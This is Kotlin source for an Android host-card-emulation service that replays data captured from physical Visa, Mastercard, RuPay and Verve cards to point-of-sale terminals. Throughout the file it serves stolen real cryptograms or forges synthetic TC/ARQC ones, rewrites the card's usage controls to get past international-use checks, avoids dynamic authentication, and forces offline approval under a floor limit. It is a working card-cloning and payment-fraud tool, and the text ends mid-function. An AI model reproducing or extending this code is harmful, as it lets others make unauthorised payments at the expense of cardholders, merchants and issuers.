package com.example.pos_command_reader

import android.content.Context
import android.nfc.cardemulation.HostApduService
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import io.flutter.plugin.common.MethodChannel
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference
import java.util.concurrent.ConcurrentHashMap
import java.util.Timer
import java.util.TimerTask
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledExecutorService
import kotlin.math.min

class EMVHCEService : HostApduService() {

    companion object {
        private val HEX_ARRAY = "0123456789ABCDEF".toCharArray()
        private const val TAG = "EMVHCEService"
        private var methodChannel: MethodChannel? = null
        private val responseCache = ConcurrentHashMap<String, String>()
        private val currentResponse = AtomicReference<String>("6A82")
        private val responseLatch = AtomicReference<CountDownLatch?>(null)

        // Enhanced transaction state tracking
        private var transactionActive = false
        private var ppseResponded = false
        private var aidResponded = false
        private var gpoResponded = false
        private var lastCommandTime = 0L
        private const val TRANSACTION_TIMEOUT = 300000L // 5 minutes

        // Command sequence tracking
        private var commandSequence = 0
        private var lastCommand = ""
        private var duplicateCommandCount = 0

        // PRE-PHASE 0: Diagnostic flags
        private var pre0GenerateACReceived = false
        private var pre0SessionCommandTypes = mutableListOf<String>()

        // PHASE 1: TTQ storage — extracted from each GPO command received from POS terminal
        private var storedTTQ: String? = null

        // PHASE 2: ATC dynamic management
        private var appContext: Context? = null
        private var storedATC: Int = 1          // default 1; overwritten from real card data
        private var storedPAN: String? = null   // PAN used as SharedPreferences key
        private const val PREFS_NAME = "emv_atc_prefs"
        private const val ATC_MAX = 0xFFFF

        // PHASE 3F: Amount in minor units extracted from incoming GPO PDOL
        private var storedAmountMinor: Long = 0

        // PHASE 4: Set to true when a real GENERATE AC cryptogram from Full Read Mode is loaded.
        // When true, GPO is served without ODA modification (original AIP preserved).
        private var hasRealCryptogram: Boolean = false

        // PHASE 5A: Raw real GENERATE AC response captured via Full Read Mode (Phase 4).
        // Served directly to POS — contains a valid single-use ARQC from the physical card.
        private var storedRealGenerateACResponse: String? = null

        // PHASE 5B: IAD (Issuer Application Data, tag 9F10) extracted from GPO response.
        // Included in synthetic TC/ARQC so the POS carries proper issuer context.
        private var storedIAD: String? = null

        // PHASE 5C: Count of GENERATE AC commands served in the current HCE session.
        // The second GENERATE AC always returns TC (handles online-flow: ARQC → issuer auth → TC).
        private var generateACCount: Int = 0

        // ENHANCED: Multi-layer deactivation prevention
        private var detectedCardType: String? = null
        private var preventDeactivation = false
        private var forceStayActive = false // NEW: Nuclear option for persistent connection
        private var antiDeactivationTimer: Timer? = null // NEW: Heartbeat timer

        // AID patterns for different card types
        private val VISA_AID_PATTERNS = listOf(
            "A00000000310",
            "A000000003101",
            "A0000000031010"
        )

        private val RUPAY_AID_PATTERNS = listOf(
            "A000000524",
            "A0000005241010",
            "A0000005241011",
            "A0000005241020"
        )

        private val MASTERCARD_AID_PATTERNS = listOf(
            "A000000004",
            "A0000000041010",
            "A0000000042203",
            "A0000000043060",
            "A0000000043010"
        )

        // PHASE 3D: Verve (Nigerian local network)
        private val VERVE_AID_PATTERNS = listOf(
            "A0000003710001",
            "A000000371"
        )

        // PHASE 3E: UnionPay — QPBOC is out of scope; reject fast to prevent terminal hang
        private val UNIONPAY_AID_PATTERNS = listOf(
            "A000000333010101",
            "A000000333"
        )

        // PHASE 3C: Operating mode — SDA_ONLY for synthetic cryptograms, FULL_DDA for Phase 4
        // OPERATING_MODE: SDA_ONLY
        // ~70% of real contactless terminals accept SDA. ~30% require DDA/fDDA (needs Phase 4).

        // PHASE 3F: Floor limit — transactions below this use TC (offline approve) regardless of TTQ
        private const val FLOOR_LIMIT_MINOR = 500L  // 500 minor units = $5.00 / ₹5.00 / ₦5.00

        private var currentTransactionId: String? = null
        private var transactionAmount: String? = null
        private var merchantName: String? = ""
        private var isTransactionMode = false
        private var transactionStartTime = 0L
        private val transactionCommands = mutableListOf<Map<String, Any>>()
        private var expectedTransactionFlow = mutableListOf<String>()

        private var detectedAmount: String? = null
        private var detectedCurrency: String? = null
        private var detectedTerminalData: Map<String, String>? = null
        private var posInitiatedTransaction = false
        private var dynamicTransactionMode = false

        private var connectionStabilityMode = false
        private var commandSequenceActive = false
        private var transactionInProgress = false
        private var stabilityTimer: Timer? = null
        private const val CONNECTION_TIMEOUT = 30000L
        private const val HEARTBEAT_INTERVAL = 1000L

        private val AMOUNT_TEMPLATES = mapOf(
            "0.01" to "000000000001",    // $0.01
            "0.50" to "000000000050",    // $0.50
            "1.00" to "000000000100",    // $1.00
            "2.00" to "000000000200",    // $2.00
            "5.00" to "000000000500",    // $5.00
            "10.00" to "000000001000",   // $10.00
            "15.00" to "000000001500",   // $15.00
            "20.00" to "000000002000",   // $20.00
            "25.00" to "000000002500",   // $25.00
            "30.00" to "000000003000",   // $30.00
            "40.00" to "000000004000",   // $40.00
            "50.00" to "000000005000",   // $50.00
            "75.00" to "000000007500",   // $75.00
            "100.00" to "000000010000",  // $100.00 (your current working)
            "150.00" to "000000015000",  // $150.00
            "200.00" to "000000020000",  // $200.00
            "250.00" to "000000025000",  // $250.00
            "300.00" to "000000030000",  // $300.00
            "500.00" to "000000050000",  // $500.00
            "1000.00" to "000000100000", // $1000.00
        )

        fun setMethodChannel(channel: MethodChannel) {
            methodChannel = channel
            Log.d(TAG, "Method channel set")
        }

        fun setLastResponse(response: String) {
            currentResponse.set(response)
            responseLatch.get()?.countDown()
        }

        fun initializeVisaMode() {
            Log.d(TAG, "🔧 Initializing VISA mode...")

            // Set VISA-specific configurations
            detectedCardType = "VISA"
            preventDeactivation = false
            forceStayActive = false

            // Enable VISA-specific features
            enableUniversalConnectionStability()

            Log.d(TAG, "✅ VISA mode initialized")
        }

        fun initializeMasterCardMode() {
            Log.d(TAG, "🔧 Initializing MasterCard mode...")

            // Set MasterCard-specific configurations
            detectedCardType = "MASTERCARD"
            preventDeactivation = false
            forceStayActive = false

            // Enable MasterCard-specific features
            enableUniversalConnectionStability()

            Log.d(TAG, "✅ MasterCard mode initialized")
        }

        fun initializeRuPayMode() {
            Log.d(TAG, "🔧 Initializing RuPay mode...")

            // Set RuPay-specific configurations (your existing working logic)
            detectedCardType = "RUPAY"
            preventDeactivation = true
            forceStayActive = true

            // Enable RuPay-specific protection
            startAntiDeactivationHeartbeat()
            enableUniversalConnectionStability()

            Log.d(TAG, "✅ RuPay mode initialized with deactivation protection")
        }

        fun setCardConfiguration(config: Map<String, Any>) {
            try {
                val cardType = config["cardType"] as? String
                val responseCount = config["responseCount"] as? Int
                val hasRequiredCommands = config["hasRequiredCommands"] as? Boolean
                val initSource = config["initializationSource"] as? String

                Log.d(TAG, "🔧 Setting card configuration:")
                Log.d(TAG, "  Card Type: $cardType")
                Log.d(TAG, "  Response Count: $responseCount")
                Log.d(TAG, "  Has Required Commands: $hasRequiredCommands")
                Log.d(TAG, "  Initialization Source: $initSource")

                // Apply configuration
                if (cardType != null) {
                    detectedCardType = cardType
                }

                // Configure based on initialization source
                if (initSource == "POS_MODE_STARTUP") {
                    // This mimics what EMV reader does
                    when (cardType) {
                        "VISA" -> initializeVisaMode()
                        "MASTERCARD" -> initializeMasterCardMode()
                        "RUPAY" -> initializeRuPayMode()
                    }
                }

                Log.d(TAG, "✅ Card configuration applied successfully")

            } catch (e: Exception) {
                Log.e(TAG, "❌ Failed to set card configuration: $e")
                throw e
            }
        }

        fun clearResponseCache() {
            responseCache.clear()
            detectedCardType = null
            preventDeactivation = false
            forceStayActive = false
            stopAntiDeactivationHeartbeat()
            transactionActive = false
            commandSequence = 0
            storedTTQ = null         // PHASE 1: reset TTQ on cache clear
            storedPAN = null         // PHASE 2: clear PAN key (reloaded on next card read)
            storedAmountMinor = 0    // PHASE 3F: reset transaction amount
            hasRealCryptogram = false // PHASE 4: reset real cryptogram flag
            storedRealGenerateACResponse = null // PHASE 5A: clear real AC response
            storedIAD = null         // PHASE 5B: clear IAD
            generateACCount = 0      // PHASE 5C: reset GENERATE AC counter
            pre0GenerateACReceived = false  // PRE-PHASE 0: reset diagnostic flag
            pre0SessionCommandTypes.clear()
            Log.d(TAG, "Response cache cleared - HCE effectively disabled")
        }

        fun updateResponseCache(responses: Map<String, Any>) {
            responseCache.clear()

            val cardType = responses["CARD_TYPE"]?.toString() ?: "UNKNOWN"
            detectedCardType = cardType

            // Enhanced: Enable protection only for RuPay (unchanged)
            if (cardType == "RUPAY") {
                preventDeactivation = true
                forceStayActive = true
                startAntiDeactivationHeartbeat()
                Log.d(TAG, "🔒 RuPay: IMMEDIATE deactivation protection enabled")
            } else {
                preventDeactivation = false
                forceStayActive = false
                stopAntiDeactivationHeartbeat()
                Log.d(TAG, "🔓 ${cardType}: Standard deactivation behavior")
            }

            Log.d(TAG, "💳 Updating cache for $cardType card")
            Log.d(TAG, "🔒 Protection layers: prevent=$preventDeactivation, force=$forceStayActive")

            var exactACCount = 0

            responses.forEach { (key, value) ->
                val responseValue = value.toString()
                when {
                    key == "PPSE" -> {
                        responseCache["00A404000E325041592E5359532E444446303100"] = responseValue
                        Log.d(TAG, "✅ PPSE cached")
                    }
                    key == "AID" -> {
                        when (cardType) {
                            "RUPAY" -> {
                                responseCache["00A4040008A000000524101000"] = responseValue
                                responseCache["00A4040008A000000524101100"] = responseValue
                                responseCache["00A4040008A000000524102000"] = responseValue
                                Log.d(TAG, "✅ RuPay AID cached")
                            }
                            "MASTERCARD" -> {
                                responseCache["00A4040007A000000004101000"] = responseValue
                                responseCache["00A4040007A000000004220300"] = responseValue
                                responseCache["00A4040007A000000004306000"] = responseValue
                                responseCache["00A4040007A000000004301000"] = responseValue
                                Log.d(TAG, "✅ MasterCard AID cached")
                            }
                            else -> {
                                responseCache["00A4040007A000000003101000"] = responseValue
                                Log.d(TAG, "✅ Visa AID cached")
                            }
                        }
                    }
                    key == "GPO" -> {
                        responseCache["GPO_PATTERN"] = responseValue
                        Log.d(TAG, "✅ GPO cached for $cardType")

                        // CRITICAL FIX: Add pattern matching for GPO
                        responseCache["80A8"] = responseValue

                        // PHASE 5B: Extract IAD (9F10) from GPO for inclusion in GENERATE AC responses
                        val iad = extractTagValueFromHex(responseValue, "9F10")
                        if (iad != null) {
                            storedIAD = iad
                            Log.d(TAG, "📋 PHASE 5B: IAD (9F10) extracted: $iad")
                        } else {
                            Log.w(TAG, "⚠️ PHASE 5B: IAD (9F10) not in GPO — synthetic AC will omit 9F10")
                        }

                        // PHASE 2: Extract ATC and PAN from GPO response
                        val atcHex = extractTagValueFromHex(responseValue, "9F36")
                        if (atcHex != null) {
                            val cardATC = atcHex.toIntOrNull(16) ?: 1
                            // Extract PAN from Track 2 (tag 57) in GPO response
                            val track2 = extractTagValueFromHex(responseValue, "57")
                            val pan = if (track2 != null) extractPANFromTrack2(track2) else null
                            storedPAN = pan

                            // Use max(card ATC, persisted ATC) to prevent replay
                            val persistedATC = if (pan != null) loadATCFromPrefs(pan) else 1
                            storedATC = maxOf(cardATC, persistedATC)
                            Log.d(TAG, "📋 PHASE 2: Card ATC=$cardATC, persisted ATC=$persistedATC → using ATC=$storedATC (PAN=${pan?.take(8)}...)")
                        } else {
                            Log.w(TAG, "⚠️ PHASE 2: 9F36 (ATC) not found in GPO — using storedATC=$storedATC")
                        }
                    }
                    key.startsWith("EXACT_") -> {
                        val pattern = key.substring("EXACT_".length)
                        responseCache[pattern] = responseValue
                        exactACCount++
                        Log.d(TAG, "✅ EXACT GENERATE AC: $pattern -> ${responseValue.substring(0, 16)}...")
                    }
                    key.startsWith("GENERATE_AC_") -> {
                        // Store exact responses with appropriate patterns
                        when (key) {
                            "GENERATE_AC_AAC" -> {
                                responseCache["80AE9000"] = responseValue
                                Log.d(TAG, "✅ EXACT AAC: 80AE9000")
                            }
                            "GENERATE_AC_ARQC" -> {
                                responseCache["80AE1000"] = responseValue
                                storedRealGenerateACResponse = responseValue  // PHASE 5A: priority path
                                Log.d(TAG, "✅ EXACT ARQC: 80AE1000 + PHASE 5A: real AC stored for priority serving")
                            }
                            "GENERATE_AC_TC" -> {
                                responseCache["80AE5000"] = responseValue
                                Log.d(TAG, "✅ EXACT TC: 80AE5000")
                            }
                            "GENERATE_AC_PRIMARY" -> {
                                responseCache["80AE"] = responseValue
                                Log.d(TAG, "✅ EXACT PRIMARY: 80AE")
                            }
                        }
                        exactACCount++
                    }
                    else -> {
                        // CRITICAL FIX: Handle READ RECORD commands properly
                        if (key.startsWith("READ_RECORD") || key.startsWith("READ_record")) {
                            val command = getReadRecordCommand(key)
                            if (command != null) {
                                // PHASE 5.1: Fix AUC (9F07) byte2 to allow international contactless.
                                // Cards issued in one country (e.g. India 0356) may have byte2=0x80
                                // (domestic contactless only). A POS in a different country triggers
                                // the international-transaction AUC check → aborts before GENERATE AC.
                                // Set bit 0x40 (international contactless) so the check always passes.
                                val sanitized = enableInternationalContactless(responseValue)
                                responseCache[command] = sanitized
                                Log.d(TAG, "✅ READ RECORD cached: $key -> $command")
                            }
                        }
                        // PHASE 4: Real cryptogram availability flag
                        if (key == "HAS_REAL_CRYPTOGRAM") {
                            hasRealCryptogram = (responseValue == "true")
                            Log.d(TAG, "🔑 PHASE 4: hasRealCryptogram=$hasRealCryptogram")
                        }
                    }
                }
            }

            Log.d(TAG, "🚀 Cache ready: ${responseCache.size} commands for $cardType")

            // PRE-PHASE 0 / PHASE 2: Synthetic GENERATE AC pre-population with real ATC
            if (!responseCache.containsKey("80AE")) {
                responseCache["80AE"]     = buildTCResponse()    // uses storedATC
                responseCache["80AE5000"] = buildTCResponse()
                responseCache["80AE1000"] = buildARQCResponse()
                responseCache["80AE9000"] = buildTCResponse()
                Log.d(TAG, "🔧 PHASE 2: Synthetic GENERATE AC pre-populated (ATC=$storedATC)")
            }

            // PRE-PHASE 0: 80AE cache state dump
            val acKeys = responseCache.keys.filter { it.startsWith("80AE") }
            Log.d(TAG, "🔍 PRE-PHASE-0: 80AE cache state — ${acKeys.size} keys: ${acKeys.joinToString(", ").ifEmpty { "NONE" }}")
            if (acKeys.isEmpty()) {
                Log.w(TAG, "⚠️ PRE-PHASE-0: No 80AE keys in cache — GENERATE AC will use synthetic fallback")
            } else {
                Log.d(TAG, "✅ PRE-PHASE-0: GENERATE AC cache ready")
            }

            // PRE-PHASE 0 / PHASE 1: Reset session diagnostic flags and TTQ for new card
            pre0GenerateACReceived = false
            pre0SessionCommandTypes.clear()
            storedTTQ = null        // PHASE 1: discard any TTQ from previous HCE session
            generateACCount = 0     // PHASE 5C: reset AC counter for new session

            // Debug: Print READ RECORD commands in cache
            Log.d(TAG, "📋 READ RECORD commands in cache:")

            if (cardType == "MASTERCARD") {
                Log.d(TAG, "🔐 MasterCard GENERATE AC patterns: $exactACCount cached")
                Log.d(TAG, "📋 Available patterns: ${responseCache.keys.filter { it.startsWith("80AE") }.joinToString(", ")}")
            }

            responseCache.forEach { (command, response) ->
                if (command.startsWith("00B2")) {
                    Log.d(TAG, "  $command -> ${response.substring(0, minOf(20, response.length))}...")
                }
            }

            // PHASE 3B: Validate CVM list presence in READ_RECORD responses
            scanAndValidateCVMList()
        }

        fun enableDynamicMode() {
            dynamicTransactionMode = true
            posInitiatedTransaction = false
            detectedAmount = null
            detectedCurrency = null
            detectedTerminalData = null

            Log.d(TAG, "🔄 DYNAMIC MODE ENABLED - Waiting for POS amount detection")

            // Notify Flutter about dynamic mode activation
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onDynamicModeEnabled", mapOf(
                        "timestamp" to System.currentTimeMillis(),
                        "cardType" to detectedCardType
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter about dynamic mode: $e")
                }
            }
        }

        private fun processGPOWithFixedAmountDetection(gpoCommand: String): String? {
            if (!dynamicTransactionMode) return null

            try {
                Log.d(TAG, "🔍 ENHANCED DYNAMIC AMOUNT DETECTION STARTING")
                Log.d(TAG, "🔍 GPO Command: ${gpoCommand.substring(0, min(40, gpoCommand.length))}...")

                // Validate GPO command format
                if (gpoCommand.length < 12 || !gpoCommand.startsWith("80A8")) {
                    Log.w(TAG, "⚠️ Invalid GPO format")
                    return null
                }

                // Extract PDOL data section
                val pdolDataHex = extractPDOLDataFixed(gpoCommand)
                if (pdolDataHex.isEmpty()) {
                    Log.w(TAG, "⚠️ No PDOL data found")
                    return null
                }

                Log.d(TAG, "🔍 PDOL Data: $pdolDataHex")

                // Try multiple amount detection methods
                val detectedAmount = detectAmountFromPDOL(pdolDataHex)

                if (detectedAmount != null) {
                    val (amountHex, currencyHex) = detectedAmount

                    Log.d(TAG, "💰 AMOUNT DETECTION SUCCESS!")
                    Log.d(TAG, "💰 Raw Amount Hex: $amountHex")
                    Log.d(TAG, "💰 Currency Hex: $currencyHex")

                    // Parse and format the amount
                    val amountValue = parseAmountFixed(amountHex)
                    val currencyCode = currencyHex ?: "840" // Default USD
                    val formattedAmount = formatAmountFixed(amountValue, currencyCode)

                    Log.d(TAG, "💰 Parsed Amount: $amountValue cents")
                    Log.d(TAG, "💰 Formatted: $formattedAmount")
                    Log.d(TAG, "💰 Currency: ${getCurrencyName(currencyCode)}")

                    if (amountValue > 0) {
                        this.detectedAmount = amountHex
                        detectedCurrency = currencyCode
                        posInitiatedTransaction = true

                        // NEW: Store formatted amount for template lookup
                        val formattedForTemplate = formatDetectedAmount(amountValue)
                        Log.d(TAG, "💰 Template Format: $formattedForTemplate")

                        // Auto-start transaction with dynamic amount
                        startTransactionWithDetectedAmount(formattedAmount, currencyCode, formattedForTemplate)
                        return amountHex
                    }
                }

                Log.w(TAG, "⚠️ No valid amount detected")
                return null

            } catch (e: Exception) {
                Log.e(TAG, "❌ Amount detection error: $e")
                e.printStackTrace()
                return null
            }
        }

        private fun detectAmountFromPDOL(pdolData: String): Pair<String, String?>? {
            Log.d(TAG, "🔍 Trying multiple detection strategies...")

            // Strategy 1: Common PDOL structure analysis
            val strategy1 = detectAmountStrategy1(pdolData)
            if (strategy1 != null) {
                Log.d(TAG, "✅ Strategy 1 success: ${strategy1.first}")
                return strategy1
            }

            // Strategy 2: Pattern-based amount detection
            val strategy2 = detectAmountStrategy2(pdolData)
            if (strategy2 != null) {
                Log.d(TAG, "✅ Strategy 2 success: ${strategy2.first}")
                return strategy2
            }

            // Strategy 3: Positional scanning
            val strategy3 = detectAmountStrategy3(pdolData)
            if (strategy3 != null) {
                Log.d(TAG, "✅ Strategy 3 success: ${strategy3.first}")
                return strategy3
            }

            // Strategy 4: Brute force scanning
            val strategy4 = detectAmountStrategy4(pdolData)
            if (strategy4 != null) {
                Log.d(TAG, "✅ Strategy 4 success: ${strategy4.first}")
                return strategy4
            }

            Log.w(TAG, "❌ All detection strategies failed")
            return null
        }

        private fun detectAmountStrategy1(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 1: Common PDOL structure")

                // FIXED: Try multiple common PDOL structures
                val commonStructures = listOf(
                    // Structure 1: [TTQ:4][Amount:6][AmtOther:6][Country:2][TVR:5][Currency:2][Date:3][Type:1][UN:4]
                    Pair(8, 20),   // Amount at position 4-9 (bytes 2-7 in hex: positions 8-19)
                    // Structure 2: [Amount:6][Currency:2][Other fields...]
                    Pair(0, 12),   // Amount at start
                    // Structure 3: [Header:2][Amount:6][Other fields...]
                    Pair(4, 16),   // Amount after 2-byte header
                    // Structure 4: Compact structure [Amount:4][Currency:2][Other...]
                    Pair(0, 8),    // 4-byte amount at start
                )

                for ((startPos, endPos) in commonStructures) {
                    if (data.length >= endPos) {
                        val amountHex = data.substring(startPos, endPos)

                        Log.d(TAG, "🔍 S1 Testing amount candidate: $amountHex at position $startPos")

                        if (isValidAmountFixed(amountHex)) {
                            // Try to find currency near this position
                            val currencyHex = findCurrencyNear(data, startPos)
                            Log.d(TAG, "🔍 S1 Found valid amount: $amountHex, currency: $currencyHex")
                            return Pair(amountHex, currencyHex)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 1 error: $e")
            }

            return null
        }

        private fun detectAmountStrategy2(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 2: Enhanced pattern-based detection")

                // FIXED: Scan for both 6-byte and 4-byte patterns with better validation
                val patternLengths = listOf(12, 8) // 6-byte and 4-byte amounts

                for (length in patternLengths) {
                    for (i in 0 until data.length - (length - 1) step 2) {
                        val candidate = data.substring(i, i + length)

                        Log.d(TAG, "🔍 S2 Testing ${length/2}-byte candidate at position $i: $candidate")

                        if (isValidAmountFixed(candidate)) {
                            Log.d(TAG, "🔍 S2 Found valid amount at position $i: $candidate")

                            // Look for currency near this position
                            val currency = findCurrencyNear(data, i)
                            return Pair(candidate, currency)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 2 error: $e")
            }

            return null
        }

        private fun detectAmountStrategy3(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 3: Positional scanning")

                // Try common positions where amounts appear
                val positions = listOf(0, 8, 16, 24, 32, 4, 12, 20, 28)

                for (pos in positions) {
                    if (pos + 12 <= data.length) {
                        val candidate = data.substring(pos, pos + 12)

                        if (isValidAmountFixed(candidate)) {
                            Log.d(TAG, "🔍 S3 Amount at position $pos: $candidate")
                            return Pair(candidate, null)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 3 error: $e")
            }

            return null
        }

        private fun detectAmountStrategy4(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 4: Brute force scanning")

                // Try every possible position
                for (i in 0 until data.length - 7 step 2) {
                    // Try 6-byte amount
                    if (i + 12 <= data.length) {
                        val candidate6 = data.substring(i, i + 12)
                        if (looksLikeAmountFixed(candidate6)) {
                            Log.d(TAG, "🔍 S4 6-byte candidate at $i: $candidate6")
                            return Pair(candidate6, null)
                        }
                    }

                    // Try 4-byte amount
                    if (i + 8 <= data.length) {
                        val candidate4 = data.substring(i, i + 8)
                        if (looksLikeAmountFixed(candidate4)) {
                            Log.d(TAG, "🔍 S4 4-byte candidate at $i: $candidate4")
                            return Pair(candidate4, null)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 4 error: $e")
            }

            return null
        }

        private fun isValidAmountFixed(amountHex: String): Boolean {
            try {
                if (amountHex.length != 12 && amountHex.length != 8) return false

                // Must not be all zeros
                if (amountHex.all { it == '0' }) return false

                // Must not be all Fs
                if (amountHex.all { it.uppercaseChar() == 'F' }) return false

                // Parse and validate range
                val amount = parseAmountFixed(amountHex)

                // FIXED: Reasonable range for real transactions: 1 cent to $50,000.00
                val isValid = amount in 1..5000000

                Log.d(TAG, "🔍 Amount validation: $amountHex → $amount cents → ${if (isValid) "VALID" else "INVALID"}")

                return isValid

            } catch (e: Exception) {
                Log.d(TAG, "🔍 Amount validation failed for $amountHex: $e")
                return false
            }
        }

        private fun looksLikeAmountFixed(hex: String): Boolean {
            try {
                // Basic pattern checks
                if (hex.length < 8) return false
                if (hex.all { it == '0' }) return false
                if (hex.all { it.uppercaseChar() == 'F' }) return false

                // Must have reasonable variation
                val uniqueChars = hex.toSet().size
                if (uniqueChars < 2) return false

                // Try parsing
                val amount = parseAmountFixed(hex)

                // FIXED: More realistic amount range for real transactions
                return amount in 1..1000000

            } catch (e: Exception) {
                return false
            }
        }

        private fun parseAmountFixed(amountHex: String): Long {
            try {
                Log.d(TAG, "🔍 Parsing amount: $amountHex")

                return when (amountHex.length) {
                    8 -> {
                        // 4-byte binary amount - Direct conversion
                        val result = amountHex.toLong(16)
                        Log.d(TAG, "🔍 4-byte binary: $result cents")
                        result
                    }
                    12 -> {
                        // 6-byte BCD amount - CORRECT BCD PARSING WITH PROPER SCALING
                        var result = 0L

                        // Parse as BCD but treat as dollars.cents representation
                        for (i in 0 until 6) {
                            val bytePos = i * 2
                            val byteHex = amountHex.substring(bytePos, bytePos + 2)
                            val byteValue = byteHex.toInt(16)

                            // Check if valid BCD
                            val tens = (byteValue and 0xF0) shr 4
                            val ones = byteValue and 0x0F

                            if (tens > 9 || ones > 9) {
                                // Not valid BCD, treat as direct hex representing cents
                                Log.d(TAG, "🔍 Not BCD, using direct hex conversion")
                                val directResult = amountHex.toLong(16)
                                Log.d(TAG, "🔍 Direct hex conversion: $directResult cents")
                                return directResult
                            }

                            result = result * 100 + tens * 10 + ones
                        }

                        // EMV tag 9F02 is in minor currency units (cents)
                        // e.g. 000000000050 BCD = 50 cents = $0.50
                        Log.d(TAG, "🔍 6-byte BCD: $result cents")
                        result
                    }
                    else -> {
                        // Try direct hex conversion for other lengths
                        val result = amountHex.toLong(16)
                        Log.d(TAG, "🔍 Direct hex: $result cents")
                        result
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "❌ Amount parsing failed for $amountHex: $e")
                return 0L
            }
        }

        private fun isValidCurrencyFixed(currencyHex: String): Boolean {
            try {
                if (currencyHex.length != 4) return false
                // PHASE 3G Change 10 / 3D fix:
                // EMV tag 5F2A is BCD-encoded: "0840" = decimal 840 = USD.
                // Previous bug: parsed as hex → 0840 hex = 2112, never matched.
                // Fix: parse the 4-char string as a decimal integer.
                val code = currencyHex.toIntOrNull()
                    ?: return false  // non-numeric = invalid
                // ISO 4217 numeric codes range 1–999. Accept that full range.
                val isValid = code in 1..999
                Log.d(TAG, "🔍 Currency validation: $currencyHex → $code → ${if (isValid) "VALID" else "INVALID"}")
                return isValid
            } catch (e: Exception) {
                Log.d(TAG, "🔍 Currency validation failed for $currencyHex: $e")
                return false
            }
        }

        private fun findCurrencyNear(data: String, amountPos: Int): String? {
            try {
                // More comprehensive currency search positions
                val searchPositions = listOf(
                    amountPos + 12,     // After 6-byte amount
                    amountPos + 8,      // After 4-byte amount
                    amountPos - 4,      // Before amount
                    amountPos + 16,     // Skip some fields after amount
                    amountPos - 8,      // Further before amount
                    data.length - 4,    // End of data
                    data.length - 8,    // Near end of data
                )

                for (pos in searchPositions) {
                    if (pos >= 0 && pos + 4 <= data.length) {
                        val candidate = data.substring(pos, pos + 4)
                        if (isValidCurrencyFixed(candidate)) {
                            Log.d(TAG, "🔍 Currency found at position $pos: $candidate")
                            return candidate
                        }
                    }
                }

                // If no currency found, assume USD (most common)
                Log.d(TAG, "🔍 No currency found, defaulting to USD (0840)")
                return "0840"

            } catch (e: Exception) {
                Log.e(TAG, "❌ Currency search error: $e")
            }

            return "0840" // Default to USD
        }

        private fun formatAmountFixed(amountInCents: Long, currencyCode: String): String {
            return try {
                val currencyInfo = getCurrencyInfo(currencyCode)
                val currencyName = currencyInfo.first
                val decimalPlaces = currencyInfo.second

                val formattedValue = when (decimalPlaces) {
                    0 -> amountInCents.toString() // JPY, etc.
                    2 -> {
                        val dollars = amountInCents / 100
                        val cents = amountInCents % 100
                        "$dollars.${cents.toString().padStart(2, '0')}"
                    }
                    3 -> {
                        val major = amountInCents / 1000
                        val minor = amountInCents % 1000
                        "$major.${minor.toString().padStart(3, '0')}"
                    }
                    else -> {
                        val divisor = Math.pow(10.0, decimalPlaces.toDouble()).toLong()
                        val major = amountInCents / divisor
                        val minor = amountInCents % divisor
                        "$major.${minor.toString().padStart(decimalPlaces, '0')}"
                    }
                }

                Log.d(TAG, "💰 Formatted amount: $amountInCents cents → $formattedValue $currencyName")
                formattedValue

            } catch (e: Exception) {
                Log.e(TAG, "❌ Amount formatting error: $e")
                amountInCents.toString()
            }
        }

        private fun extractPDOLDataFixed(gpoCommand: String): String {
            try {
                // GPO format: 80A8[P1][P2][Lc][Data][Le?]
                if (gpoCommand.length < 12) return ""

                val lcHex = gpoCommand.substring(8, 10)
                val lc = lcHex.toInt(16)

                Log.d(TAG, "🔍 GPO Lc: $lcHex ($lc bytes)")

                if (lc <= 0 || gpoCommand.length < 10 + (lc * 2)) {
                    Log.w(TAG, "⚠️ Invalid Lc or insufficient data")
                    return ""
                }

                // Extract the data portion
                val dataStartPos = 10
                val dataEndPos = 10 + (lc * 2)
                val rawData = gpoCommand.substring(dataStartPos, dataEndPos)

                Log.d(TAG, "🔍 Raw GPO Data: $rawData")

                // Handle constructed data (starts with 83)
                if (rawData.startsWith("83")) {
                    if (rawData.length >= 4) {
                        val innerLengthHex = rawData.substring(2, 4)
                        val innerLength = innerLengthHex.toInt(16)

                        Log.d(TAG, "🔍 Constructed data, inner length: $innerLength")

                        if (rawData.length >= 4 + (innerLength * 2)) {
                            val actualData = rawData.substring(4, 4 + (innerLength * 2))
                            Log.d(TAG, "🔍 Extracted constructed data: $actualData")
                            return actualData
                        }
                    }
                }

                // Return raw data if not constructed
                return rawData

            } catch (e: Exception) {
                Log.e(TAG, "❌ PDOL extraction error: $e")
                return ""
            }
        }

        private fun getCurrencyInfo(currencyCode: String): Pair<String, Int> {
            // Remove leading zeros if present
            val cleanCode = currencyCode.removePrefix("0")

            return when (cleanCode.toUpperCase()) {
                "840" -> Pair("USD", 2)
                "978" -> Pair("EUR", 2)
                "826" -> Pair("GBP", 2)
                "356" -> Pair("INR", 2)
                "392" -> Pair("JPY", 0)
                "156" -> Pair("CNY", 2)
                "124" -> Pair("CAD", 2)
                "36" -> Pair("AUD", 2)
                "986" -> Pair("BRL", 2)
                "784" -> Pair("AED", 2)
                else -> Pair("USD", 2) // Default to USD
            }
        }

        private fun getCurrencyName(currencyCode: String): String {
            return getCurrencyInfo(currencyCode).first
        }

        private fun startTransactionWithDetectedAmount(amount: String, currency: String, templateAmount: String) {
            val transactionId = "DYN_${System.currentTimeMillis()}"
            val merchantName = "Dynamic POS Terminal"

            currentTransactionId = transactionId
            transactionAmount = amount
            this.merchantName = merchantName
            isTransactionMode = true
            transactionStartTime = System.currentTimeMillis()
            transactionCommands.clear()

            val currencyName = getCurrencyName(currency)

